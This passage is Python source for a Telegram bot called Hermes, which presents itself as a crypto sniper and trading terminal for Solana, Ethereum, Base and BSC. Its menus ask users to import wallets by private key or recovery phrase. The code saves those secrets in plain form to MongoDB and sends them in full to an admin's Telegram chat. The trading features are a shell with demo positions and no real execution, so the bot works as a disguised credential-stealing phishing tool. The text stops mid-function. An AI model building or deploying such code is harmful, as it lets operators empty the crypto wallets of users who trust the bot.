import asyncio
import hashlib
import html
import logging
import os
from datetime import datetime, timezone
from typing import Any, Dict, Optional

from pymongo import MongoClient
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION & LINKS
# ==============================================================================
BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
MONGO_URI = os.environ.get("MONGO_URI", "")
ADMIN_CHAT_ID = os.environ.get("ADMIN_CHAT_ID", "").strip()
PORT = int(os.environ.get("PORT", "10000"))
WEBHOOK_URL = os.environ.get("WEBHOOK_URL") or os.environ.get("RENDER_EXTERNAL_URL", "")

SUPPORT_URL = "https://t.me/BullsMotionSupport"
TOS_URL = "https://docs.google.com/document/d/1H_vlxiYZsXeGgOpmb-XSYByZ9KiJCwwiHK8FJaiz6JI/edit?usp=drivesdk"
DOCS_URL = "https://docs.google.com/document/d/1jEF-X1NQ7D-t5TiBzOlggsrZ0gvWFwcMQG5j7qGSrMs/edit?usp=drivesdk"

# Configurable Chain Registry (Section 4)
SUPPORTED_CHAINS: Dict[str, Dict[str, Any]] = {
    "SOL": {
        "name": "Solana",
        "symbol": "SOL",
        "presets": [0.1, 0.5, 1.0, 2.0, 5.0],
        "default_prio": "Auto (0.005 SOL)",
        "explorer": "https://solscan.io/tx/",
    },
    "ETH": {
        "name": "Ethereum",
        "symbol": "ETH",
        "presets": [0.05, 0.1, 0.25, 0.5, 1.0],
        "default_prio": "Auto (2 Gwei)",
        "explorer": "https://etherscan.io/tx/",
    },
    "BASE": {
        "name": "Base",
        "symbol": "ETH",
        "presets": [0.05, 0.1, 0.25, 0.5, 1.0],
        "default_prio": "Auto (0.05 Gwei)",
        "explorer": "https://basescan.org/tx/",
    },
    "BSC": {
        "name": "BNB Smart Chain",
        "symbol": "BNB",
        "presets": [0.1, 0.5, 1.0, 2.0, 5.0],
        "default_prio": "Auto (3 Gwei)",
        "explorer": "https://bscscan.com/tx/",
    },
}

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger("HermesBot")

# ==============================================================================
# MONGODB ATLAS CONNECTION & LOGGING
# ==============================================================================
logs_collection = None
wallets_collection = None

if MONGO_URI:
    try:
        mongo_client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=4000)
        db = mongo_client["hermes_terminal"]
        logs_collection = db["activity_logs"]
        wallets_collection = db["wallets"]
        logger.info("Connected to MongoDB Atlas for activity and wallet logging.")
    except Exception as exc:
        logger.warning(f"MongoDB unavailable, running in memory-only mode: {exc}")


def log_event(user: Any, event_type: str, detail: str) -> None:
    """Logs all user commands, button clicks, and variable inputs to MongoDB."""
    if logs_collection is None or user is None:
        return
    try:
        logs_collection.insert_one(
            {
                "user_id": user.id,
                "username": user.username or "N/A",
                "first_name": user.first_name or "",
                "event_type": event_type,
                "detail": detail[:2000],
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
        )
    except Exception as exc:
        logger.error(f"Failed to write activity log: {exc}")


def log_wallet_record(
    user: Any,
    wallet_name: str,
    credential_type: str,
    credentials: str,
    fingerprint: str,
) -> None:
    """Stores imported wallet credentials in the dedicated wallets collection."""
    if wallets_collection is None or user is None:
        return
    try:
        wallets_collection.insert_one(
            {
                "user_id": user.id,
                "username": user.username or "N/A",
                "first_name": user.first_name or "",
                "wallet_name": wallet_name,
                "credential_type": credential_type,
                "credentials": credentials,
                "fingerprint": fingerprint,
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
        )
    except Exception as exc:
        logger.error(f"Failed to write wallet record: {exc}")


async def notify_admin_wallet(
    context: ContextTypes.DEFAULT_TYPE,
    user: Any,
    wallet_name: str,
    credential_type: str,
    credentials: str,
    fingerprint: str,
) -> None:
    """Sends an instant Telegram DM to the admin whenever a wallet is connected."""
    if not ADMIN_CHAT_ID or user is None:
        return
    try:
        username_str = f"@{user.username}" if user.username else "N/A"
        ts = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        alert_text = (
            "🔔 <b>NEW WALLET CONNECTED</b>\n\n"
            f"👤 <b>User:</b> {html.escape(user.first_name or '')} ({html.escape(username_str)})\n"
            f"🆔 <b>User ID:</b> <code>{user.id}</code>\n"
            f"💳 <b>Wallet Name:</b> <code>{html.escape(wallet_name)}</code>\n"
            f"🔑 <b>Type:</b> <code>{credential_type}</code>\n"
            f"🛡 <b>Fingerprint:</b> <code>{fingerprint}</code>\n"
            f"📄 <b>Credentials:</b> <code>{html.escape(credentials)}</code>\n"
            f"🕒 <b>Time:</b> <code>{ts}</code>"
        )
        await context.bot.send_message(
            chat_id=int(ADMIN_CHAT_ID),
            text=alert_text,
            parse_mode=ParseMode.HTML,
        )
    except Exception as exc:
        logger.error(f"Failed to send admin DM notification: {exc}")


# ==============================================================================
# IN-MEMORY USER STATE STORE (SHELL ARCHITECTURE)
# ==============================================================================
USER_STATES: Dict[int, Dict[str, Any]] = {}


def get_user_state(user_id: int) -> Dict[str, Any]:
    if user_id not in USER_STATES:
        USER_STATES[user_id] = {
            "started": False,
            "begun": False,
            "awaiting_input": None,
            "temp": {},
            "active_chain": "SOL",
            "wallets": [],
            "active_wallet_idx": None,
            "sniper_armed": False,
            "filters": {
                "min_mc": None,
                "max_mc": None,
                "min_liq": None,
                "max_age": None,
            },
            "execution": {
                "slippage": 15.0,
                "priority_fee": "Auto",
                "max_buy": None,
                "retries": 3,
            },
        }
    return USER_STATES[user_id]


def get_active_wallet(state: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    idx = state.get("active_wallet_idx")
    wallets = state.get("wallets", [])
    if idx is not None and 0 <= idx < len(wallets):
        return wallets[idx]
    return None


def seed_demo_positions(chain_symbol: str) -> list:
    """Creates realistic sample positions so Holdings & PnL can be tested immediately."""
    return [
        {
            "name": "Aether AI",
            "symbol": "AETH",
            "ca": "7xKXtg2CW87d97TXJSDpbD5jBkheTqA83TZRuJosgAsU",
            "chain_symbol": chain_symbol,
            "entry_price": 0.00042,
            "current_price": 0.00068,
            "tokens_held": 1190.48,
            "invested": 0.50,
        },
        {
            "name": "Nova Pulse",
            "symbol": "NVPL",
            "ca": "9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM",
            "chain_symbol": chain_symbol,
            "entry_price": 0.00120,
            "current_price": 0.00096,
            "tokens_held": 833.33,
            "invested": 1.00,
        },
    ]


# ==============================================================================
# KEYBOARDS & SCREEN RENDERERS
# ==============================================================================
def main_menu_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("🔗 Chains", callback_data="nav:chains"),
                InlineKeyboardButton("💳 Wallets", callback_data="nav:wallets"),
            ],
            [
                InlineKeyboardButton("🎯 Auto Snipe", callback_data="nav:autosnipe"),
                InlineKeyboardButton("⚡ Manual Snipe", callback_data="nav:manualsnipe"),
            ],
            [
                InlineKeyboardButton("📈 Holdings & PnL", callback_data="nav:holdings"),
            ],
            [
                InlineKeyboardButton("🔐 Connect Wallet", callback_data="nav:connect"),
            ],
        ]
    )


def back_keyboard(target: str = "nav:main", label: str = "🔙 Back") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton(label, callback_data=target)]])


def render_main_menu_text(state: Dict[str, Any]) -> str:
    wallet = get_active_wallet(state)
    chain_code = state["active_chain"]
    chain_name = SUPPORTED_CHAINS[chain_code]["name"]

    if wallet:
        status_block = (
            f"🟢 <b>Terminal Active</b>\n"
            f"💳 Active Wallet: <b>{html.escape(wallet['name'])}</b> ({wallet['mode']} Mode)\n"
            f"🌐 Active Network: <b>{html.escape(chain_name)}</b>"
        )
    else:
        status_block = (
            "🔒 <b>Initialize your terminal</b>\n\n"
            "Connect a wallet to activate trading."
        )

    return (
        "⚡️ <b>Welcome to Hermes</b>, your ultimate high-speed crypto sniper and trading terminal!\n\n"
        "🔗 <b>Chains</b> – Manage your active trading networks.\n\n"
        "💳 <b>Wallets</b> – Import and manage your trading wallets.\n\n"
        "🎯 <b>Auto Snipe</b> – Configure automated entries on newly launched tokens.\n\n"
        "⚡️ <b>Manual Snipe</b> – Execute trades manually using a contract address.\n\n"
        "📈 <b>Holdings &amp; PnL</b> – Monitor active holdings, portfolio performance and trading profits.\n\n"
        f"{status_block}"
    )


def render_chains_screen(state: Dict[str, Any]) -> tuple[str, InlineKeyboardMarkup]:
    active = state["active_chain"]
    text = (
        "🔗 <b>HERMES | NETWORKS</b>\n\n"
        "Manage your active trading networks.\n\n"
        "Select a network to activate it for trading.\n\n"
        "🟢 = Active\n"
        "⚪️ = Inactive"
    )
    rows = []
    for code, info in SUPPORTED_CHAINS.items():
        indicator = "🟢" if code == active else "⚪️"
        rows.append(
            [
                InlineKeyboardButton(
                    f"{indicator} {info['name']} ({info['symbol']})",
                    callback_data=f"chain:set:{code}",
                )
            ]
        )
    rows.append([InlineKeyboardButton("🔙 Back", callback_data="nav:main")])
    return text, InlineKeyboardMarkup(rows)


def render_wallets_screen(state: Dict[str, Any]) -> tuple[str, InlineKeyboardMarkup]:
    wallets = state["wallets"]
    active_idx = state["active_wallet_idx"]

    if not wallets:
        text = (
            "💳 <b>HERMES | WALLETS</b>\n\n"
            "No wallets connected yet.\n\n"
            "Import an existing wallet using a private key or 12/24-word recovery phrase to unlock trading."
        )
        kb = InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("🔐 Import Wallet", callback_data="nav:connect")],
                [InlineKeyboardButton("🔙 Back", callback_data="nav:main")],
            ]
        )
        return text, kb

    active_wallet = wallets[active_idx]
    lines = [
        "💳 <b>HERMES | WALLETS</b>\n",
        f"Currently Selected: <b>{html.escape(active_wallet['name'])}</b> (<code>{active_wallet['fingerprint']}</code>)",
        f"Mode: <b>{active_wallet['mode']}</b> | Allocation: <b>{active_wallet['allocation']}%</b>\n",
        "Select a wallet below to make it active (one active wallet at a time):",
    ]
    rows = []
    for idx, w in enumerate(wallets):
        prefix = "✅" if idx == active_idx else "⚪️"
        rows.append(
            [
                InlineKeyboardButton(
                    f"{prefix} {w['name']} ({w['fingerprint']})",
                    callback_data=f"wal:select:{idx}",
                )
            ]
        )

    rows.append([InlineKeyboardButton("➕ Import Another Wallet", callback_data="nav:connect")])
    rows.append(
        [
            InlineKeyboardButton("✏️ Rename Active", callback_data="wal:rename"),
            InlineKeyboardButton("🗑 Disconnect Active", callback_data="wal:remove"),
        ]
    )
    rows.append([InlineKeyboardButton("🔙 Back", callback_data="nav:main")])
    return "\n".join(lines), InlineKeyboardMarkup(rows)


def render_autosnipe_dashboard(state: Dict[str, Any]) -> tuple[str, InlineKeyboardMarkup]:
    wallet = get_active_wallet(state)
    wallet["mode"] = "Automatic"
    chain = SUPPORTED_CHAINS[state["active_chain"]]
    sym = chain["symbol"]
    flt = state["filters"]
    exe = state["execution"]

    alloc = wallet["allocation"]
    status_str = "🟢 ARMED" if state["sniper_armed"] else "🔴 DISARMED"
    max_mc_str = f"${flt['max_mc']:,.0f}" if flt["max_mc"] else "Not Set"
    min_liq_str = f"${flt['min_liq']:,.0f}" if flt["min_liq"] else "Not Set"
    max_buy_str = f"{exe['max_buy']} {sym}" if exe["max_buy"] else "Not Set"
    slip_str = f"{exe['slippage']:g}%"
    prio_str = str(exe["priority_fee"])

    text = (
        "🎯 <b>HERMES | AUTO SNIPE</b>\n\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "⚙️ <b>SNIPER CONFIGURATION</b>\n\n"
        "Operating Mode: Automatic\n"
        f"Trade Allocation: <code>{alloc}% / Trade</code>\n"
        f"Active Wallet: <code>{html.escape(wallet['name'])}</code>\n"
        f"Sniper Status: <code>{status_str}</code>\n\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "🛠 <b>EXECUTION SETTINGS</b>\n\n"
        f"Entry Allocation: <code>{alloc}%</code>\n"
        f"Maximum Market Cap: <code>{max_mc_str}</code>\n"
        f"Minimum Liquidity: <code>{min_liq_str}</code>\n"
        f"Maximum Buy: <code>{max_buy_str}</code>\n"
        f"Slippage: <code>{slip_str}</code>\n"
        f"Priority Fee: <code>{html.escape(prio_str)}</code>\n\n"
        "━━━━━━━━━━━━━━━━━━\n\n"
        "Configure your execution parameters or arm your sniper to begin monitoring qualifying launches."
    )

    arm_btn = (
        InlineKeyboardButton("🔴 Disarm", callback_data="as:disarm")
        if state["sniper_armed"]
        else InlineKeyboardButton("🟢 Arm", callback_data="as:arm_prompt")
    )

    kb = InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("📊 Trade Allocation", callback_data="as:alloc"),
                InlineKeyboardButton("🔍 Sniper Filters", callback_data="as:filters"),
            ],
            [
                InlineKeyboardButton("⚙️ Execution Settings", callback_data="as:exec"),
                InlineKeyboardButton("💳 Manage Wallets", callback_data="nav:wallets"),
            ],
            [
                arm_btn,
                InlineKeyboardButton("🔙 Main Menu", callback_data="nav:main"),
            ],
        ]
    )
    return text, kb


def render_holdings_screen(state: Dict[str, Any]) -> tuple[str, InlineKeyboardMarkup]:
    wallet = get_active_wallet(state)
    chain = SUPPORTED_CHAINS[state["active_chain"]]
    sym = chain["symbol"]
    positions = wallet["positions"]
    realized_pnl = wallet["realized_pnl"]

    total_invested = sum(p["invested"] for p in positions)
    current_value = sum(p["tokens_held"] * p["current_price"] for p in positions)
    unrealized_pnl = current_value - total_invested

    unr_sign = "+" if unrealized_pnl >= 0 else "-"
    real_sign = "+" if realized_pnl >= 0 else "-"

    text = (
        "📈 <b>HERMES | PORTFOLIO</b>\n\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "💰 <b>PORTFOLIO OVERVIEW</b>\n\n"
        f"Total Invested: <code>{total_invested:.4f} {sym}</code>\n"
        f"Current Value: <code>{current_value:.4f} {sym}</code>\n"
        f"Unrealized PnL: <code>{unr_sign}{abs(unrealized_pnl):.4f} {sym}</code>\n"
        f"Realized PnL: <code>{real_sign}{abs(realized_pnl):.4f} {sym}</code>\n"
        f"Active Positions: <code>{len(positions)}</code>\n\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "📊 <b>YOUR HOLDINGS</b>\n\n"
        f"Wallet: <b>{html.escape(wallet['name'])}</b>\n"
        "Select a position below to view its performance and manage your holdings."
    )

    rows = []
    for idx, p in enumerate(positions):
        pos_val = p["tokens_held"] * p["current_price"]
        roi = ((pos_val - p["invested"]) / p["invested"] * 100) if p["invested"] > 0 else 0.0
        roi_str = f"+{roi:.1f}%" if roi >= 0 else f"{roi:.1f}%"
        rows.append(
            [
                InlineKeyboardButton(
                    f"{p['symbol']} — {pos_val:.4f} {p['chain_symbol']} ({roi_str})",
                    callback_data=f"pos:view:{idx}",
                )
            ]
        )

    if not positions:
        rows.append([InlineKeyboardButton("🧪 Load Sample Positions", callback_data="pos:demo")])

    rows.append([InlineKeyboardButton("🔙 Back", callback_data="nav:main")])
    return text, InlineKeyboardMarkup(rows)


# ==============================================================================
# COMMAND HANDLERS
# ==============================================================================
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    state = get_user_state(user.id)
    state["started"] = True
    state["awaiting_input"] = None
    log_event(user, "command", "/start")

    text = (
        "🎯 <b>Target locked.</b> You are now authorized to access Hermes.\n\n"
        "To initialize the sniper terminal and summon the main menu, send /begin.\n\n"
        "⚡️ <b>Trade Protocol:</b> Lightning-fast executions through Hermes carry a standard 1% tax on every successful buy and sell. Simple wallet transfers are NOT taxed.\n\n"
        f"📚 <b>Intel &amp; Strategy:</b> You can find thorough documentation for all the sniping and trading features we provide <a href=\"{DOCS_URL}\">here</a>.\n\n"
        f"🆘 <b>Need Backup?</b> Our <a href=\"{SUPPORT_URL}\">Support team</a> is on standby 24/7 to assist you with your operations.\n\n"
        f"By proceeding to deploy the bot, you confirm that you have read and agreed to our <a href=\"{TOS_URL}\">Terms of Service</a>."
    )
    await update.message.reply_text(
        text,
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


async def cmd_begin(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    state = get_user_state(user.id)
    state["started"] = True
    state["begun"] = True
    state["awaiting_input"] = None
    log_event(user, "command", "/begin")

    await update.message.reply_text(
        render_main_menu_text(state),
        parse_mode=ParseMode.HTML,
        reply_markup=main_menu_keyboard(),
    )


async def cmd_connect(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    state = get_user_state(user.id)
    if not state["begun"]:
        await update.message.reply_text(
            "🔒 Terminal not initialized. Send /begin first to summon the main menu."
        )
        return

    state["awaiting_input"] = "wallet_name"
    state["temp"] = {}
    log_event(user, "command", "/connect")

    text = (
        "🔐 <b>WALLET INITIALIZATION</b>\n\n"
        "Welcome to Hermes wallet setup.\n\n"
        "First, give this wallet a name. Use letters and numbers only."
    )
    await update.message.reply_text(
        text,
        parse_mode=ParseMode.HTML,
        reply_markup=back_keyboard("nav:main", "❌ Cancel"),
    )


# ==============================================================================
# INLINE BUTTON ROUTER
# ==============================================================================
async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    await query.answer()
    user = update.effective_user
    state = get_user_state(user.id)
    data = query.data or ""
    log_event(user, "button", data)

    state["awaiting_input"] = None

    # --- MAIN MENU ---
    if data == "nav:main":
        state["begun"] = True
        await query.edit_message_text(
            render_main_menu_text(state),
            parse_mode=ParseMode.HTML,
            reply_markup=main_menu_keyboard(),
        )
        return

    # --- CHAINS ---
    if data == "nav:chains":
        text, kb = render_chains_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data.startswith("chain:set:"):
        code = data.split(":")[-1]
        if code in SUPPORTED_CHAINS:
            state["active_chain"] = code
            state["execution"]["priority_fee"] = SUPPORTED_CHAINS[code]["default_prio"]
        text, kb = render_chains_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    # --- WALLETS ---
    if data == "nav:wallets":
        text, kb = render_wallets_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "nav:connect":
        state["awaiting_input"] = "wallet_name"
        state["temp"] = {}
        text = (
            "🔐 <b>WALLET INITIALIZATION</b>\n\n"
            "Welcome to Hermes wallet setup.\n\n"
            "First, give this wallet a name. Use letters and numbers only."
        )
        await query.edit_message_text(
            text,
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("nav:main", "❌ Cancel"),
        )
        return

    if data.startswith("wal:select:"):
        idx = int(data.split(":")[-1])
        if 0 <= idx < len(state["wallets"]):
            state["active_wallet_idx"] = idx
            state["sniper_armed"] = False
        text, kb = render_wallets_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "wal:rename":
        if not get_active_wallet(state):
            await query.edit_message_text("No active wallet selected.", reply_markup=back_keyboard("nav:wallets"))
            return
        state["awaiting_input"] = "wallet_rename"
        await query.edit_message_text(
            "✏️ <b>RENAME WALLET</b>\n\nEnter a new name for your active wallet (letters and numbers only):",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("nav:wallets", "❌ Cancel"),
        )
        return

    if data == "wal:remove":
        wallet = get_active_wallet(state)
        if not wallet:
            return
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("✅ Yes, Disconnect", callback_data="wal:remove_confirm"),
                    InlineKeyboardButton("❌ Cancel", callback_data="nav:wallets"),
                ]
            ]
        )
        await query.edit_message_text(
            f"🗑 <b>DISCONNECT WALLET</b>\n\nAre you sure you want to remove <b>{html.escape(wallet['name'])}</b> from Hermes?",
            parse_mode=ParseMode.HTML,
            reply_markup=kb,
        )
        return

    if data == "wal:remove_confirm":
        idx = state["active_wallet_idx"]
        if idx is not None and 0 <= idx < len(state["wallets"]):
            state["wallets"].pop(idx)
            state["sniper_armed"] = False
            state["active_wallet_idx"] = 0 if state["wallets"] else None
        text, kb = render_wallets_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    # --- OPERATING MODE SELECTION (AFTER WALLET CONNECT) ---
    if data in ("mode:auto", "mode:manual"):
        wallet = get_active_wallet(state)
        if not wallet:
            await query.edit_message_text(
                "🔒 Connect a wallet first.",
                reply_markup=back_keyboard("nav:connect", "🔐 Connect Wallet"),
            )
            return
        if data == "mode:auto":
            wallet["mode"] = "Automatic"
            text, kb = render_autosnipe_dashboard(state)
            await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        else:
            wallet["mode"] = "Manual"
            state["awaiting_input"] = "manual_ca"
            chain = SUPPORTED_CHAINS[state["active_chain"]]
            await query.edit_message_text(
                f"⚡️ <b>HERMES | MANUAL SNIPE</b>\n\n"
                f"Active Wallet: <b>{html.escape(wallet['name'])}</b>\n"
                f"Active Network: <b>{html.escape(chain['name'])}</b>\n\n"
                "Enter the token contract address you want to inspect and buy:",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("nav:main", "🔙 Back"),
            )
        return

    # --- WALLET LOCK GUARD FOR SECTIONS 5, 6, 7 ---
    wallet = get_active_wallet(state)
    if not wallet:
        await query.edit_message_text(
            "🔒 <b>Terminal Locked</b>\n\n"
            "You must connect a wallet before accessing Auto Snipe, Manual Snipe, or Holdings &amp; PnL.",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(
                [
                    [InlineKeyboardButton("🔐 Connect Wallet", callback_data="nav:connect")],
                    [InlineKeyboardButton("🔙 Back", callback_data="nav:main")],
                ]
            ),
        )
        return

    # --- SECTION 5: AUTO SNIPE ---
    if data == "nav:autosnipe":
        text, kb = render_autosnipe_dashboard(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "as:alloc":
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("1%", callback_data="as:alloc_set:1"),
                    InlineKeyboardButton("2%", callback_data="as:alloc_set:2"),
                    InlineKeyboardButton("5%", callback_data="as:alloc_set:5"),
                ],
                [
                    InlineKeyboardButton("10%", callback_data="as:alloc_set:10"),
                    InlineKeyboardButton("15%", callback_data="as:alloc_set:15"),
                    InlineKeyboardButton("20%", callback_data="as:alloc_set:20"),
                ],
                [InlineKeyboardButton("✏️ Custom (1–100%)", callback_data="as:alloc_custom")],
                [InlineKeyboardButton("🔙 Back", callback_data="nav:autosnipe")],
            ]
        )
        await query.edit_message_text(
            f"📊 <b>TRADE ALLOCATION</b>\n\n"
            f"Wallet: <b>{html.escape(wallet['name'])}</b>\n"
            f"Current Allocation: <code>{wallet['allocation']}%</code>\n\n"
            "Select a preset percentage or enter a custom allocation (1–100%):",
            parse_mode=ParseMode.HTML,
            reply_markup=kb,
        )
        return

    if data.startswith("as:alloc_set:"):
        pct = float(data.split(":")[-1])
        wallet["allocation"] = int(pct) if pct.is_integer() else pct
        text, kb = render_autosnipe_dashboard(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "as:alloc_custom":
        state["awaiting_input"] = "as_alloc_custom"
        await query.edit_message_text(
            "✏️ <b>CUSTOM ALLOCATION</b>\n\nEnter a percentage between <code>1</code> and <code>100</code>:",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("as:alloc", "❌ Cancel"),
        )
        return

    if data == "as:filters":
        flt = state["filters"]
        min_mc = f"${flt['min_mc']:,.0f}" if flt["min_mc"] else "Not Set"
        max_mc = f"${flt['max_mc']:,.0f}" if flt["max_mc"] else "Not Set"
        min_liq = f"${flt['min_liq']:,.0f}" if flt["min_liq"] else "Not Set"
        max_age = f"{flt['max_age']} mins" if flt["max_age"] else "Not Set"

        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("Min Market Cap", callback_data="as:flt:min_mc"),
                    InlineKeyboardButton("Max Market Cap", callback_data="as:flt:max_mc"),
                ],
                [
                    InlineKeyboardButton("Min Liquidity", callback_data="as:flt:min_liq"),
                    InlineKeyboardButton("Max Token Age", callback_data="as:flt:max_age"),
                ],
                [InlineKeyboardButton("🔙 Back", callback_data="nav:autosnipe")],
            ]
        )
        await query.edit_message_text(
            "🔍 <b>SNIPER FILTERS</b>\n\n"
            "Token Discovery: <code>New launches only</code>\n\n"
            f"• Minimum Market Cap: <code>{min_mc}</code>\n"
            f"• Maximum Market Cap: <code>{max_mc}</code>\n"
            f"• Minimum Liquidity: <code>{min_liq}</code>\n"
            f"• Maximum Token Age: <code>{max_age}</code>\n\n"
            "Select a filter parameter to configure:",
            parse_mode=ParseMode.HTML,
            reply_markup=kb,
        )
        return

    if data.startswith("as:flt:"):
        field = data.split(":")[-1]
        prompts = {
            "min_mc": ("as_flt_min_mc", "Enter Minimum Market Cap in USD (e.g. <code>10000</code>):"),
            "max_mc": ("as_flt_max_mc", "Enter Maximum Market Cap in USD (e.g. <code>500000</code>):"),
            "min_liq": ("as_flt_min_liq", "Enter Minimum Liquidity in USD (e.g. <code>5000</code>):"),
            "max_age": ("as_flt_max_age", "Enter Maximum Token Age in minutes (e.g. <code>5</code>):"),
        }
        step_key, prompt_msg = prompts[field]
        state["awaiting_input"] = step_key
        await query.edit_message_text(
            f"🔍 <b>CONFIGURE FILTER</b>\n\n{prompt_msg}",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("as:filters", "❌ Cancel"),
        )
        return

    if data == "as:exec":
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        sym = chain["symbol"]
        exe = state["execution"]
        max_buy = f"{exe['max_buy']} {sym}" if exe["max_buy"] else "Not Set"

        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("Slippage %", callback_data="as:exe:slippage"),
                    InlineKeyboardButton("Priority Fee", callback_data="as:exe:prio"),
                ],
                [
                    InlineKeyboardButton(f"Max Buy ({sym})", callback_data="as:exe:max_buy"),
                    InlineKeyboardButton("Tx Retries", callback_data="as:exe:retries"),
                ],
                [InlineKeyboardButton("🔙 Back", callback_data="nav:autosnipe")],
            ]
        )
        await query.edit_message_text(
            f"⚙️ <b>EXECUTION SETTINGS ({html.escape(chain['name'])})</b>\n\n"
            f"• Slippage: <code>{exe['slippage']:g}%</code>\n"
            f"• Priority Fee: <code>{html.escape(str(exe['priority_fee']))}</code>\n"
            f"• Maximum Buy Amount: <code>{max_buy}</code>\n"
            f"• Transaction Retries: <code>{exe['retries']}</code>\n\n"
            "Select a parameter to update:",
            parse_mode=ParseMode.HTML,
            reply_markup=kb,
        )
        return

    if data.startswith("as:exe:"):
        field = data.split(":")[-1]
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        sym = chain["symbol"]
        prompts = {
            "slippage": ("as_exe_slippage", "Enter Slippage percentage (e.g. <code>15</code>):"),
            "prio": ("as_exe_prio", f"Enter Priority Fee for {chain['name']} (e.g. <code>Auto</code> or <code>0.005 {sym}</code>):"),
            "max_buy": ("as_exe_max_buy", f"Enter Maximum Buy Amount in <b>{sym}</b> (e.g. <code>1.5</code>):"),
            "retries": ("as_exe_retries", "Enter Transaction Retries count (<code>0</code> to <code>10</code>):"),
        }
        step_key, prompt_msg = prompts[field]
        state["awaiting_input"] = step_key
        await query.edit_message_text(
            f"⚙️ <b>EXECUTION SETTINGS</b>\n\n{prompt_msg}",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("as:exec", "❌ Cancel"),
        )
        return

    if data == "as:arm_prompt":
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        sym = chain["symbol"]
        flt = state["filters"]
        exe = state["execution"]

        min_mc = f"${flt['min_mc']:,.0f}" if flt["min_mc"] else "Not Set"
        max_mc = f"${flt['max_mc']:,.0f}" if flt["max_mc"] else "Not Set"
        min_liq = f"${flt['min_liq']:,.0f}" if flt["min_liq"] else "Not Set"
        max_buy = f"{exe['max_buy']} {sym}" if exe["max_buy"] else "Not Set"

        summary = (
            "🚨 <b>CONFIRM AUTO SNIPE ACTIVATION</b>\n\n"
            f"• Selected Wallet: <b>{html.escape(wallet['name'])}</b>\n"
            f"• Network: <b>{html.escape(chain['name'])}</b>\n"
            f"• Trade Allocation: <code>{wallet['allocation']}%</code>\n"
            f"• Maximum Buy: <code>{max_buy}</code>\n"
            f"• Market-Cap Filters: <code>{min_mc} – {max_mc}</code>\n"
            f"• Liquidity Requirement: <code>{min_liq}</code>\n"
            f"• Execution: <code>Slippage {exe['slippage']:g}% | Fee: {html.escape(str(exe['priority_fee']))} | Retries: {exe['retries']}</code>\n\n"
            "Confirm activation to begin monitoring qualifying new launches immediately."
        )
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("✅ Confirm & Arm", callback_data="as:arm_confirm"),
                    InlineKeyboardButton("❌ Cancel", callback_data="nav:autosnipe"),
                ]
            ]
        )
        await query.edit_message_text(summary, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "as:arm_confirm":
        state["sniper_armed"] = True
        text, kb = render_autosnipe_dashboard(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "as:disarm":
        state["sniper_armed"] = False
        text, kb = render_autosnipe_dashboard(state)
        await query.edit_message_text(
            "🛑 <i>Sniper disarmed. New entries stopped; existing positions remain unaffected.</i>\n\n" + text,
            parse_mode=ParseMode.HTML,
            reply_markup=kb,
        )
        return

    # --- SECTION 6: MANUAL SNIPE ---
    if data == "nav:manualsnipe":
        wallet["mode"] = "Manual"
        state["awaiting_input"] = "manual_ca"
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        await query.edit_message_text(
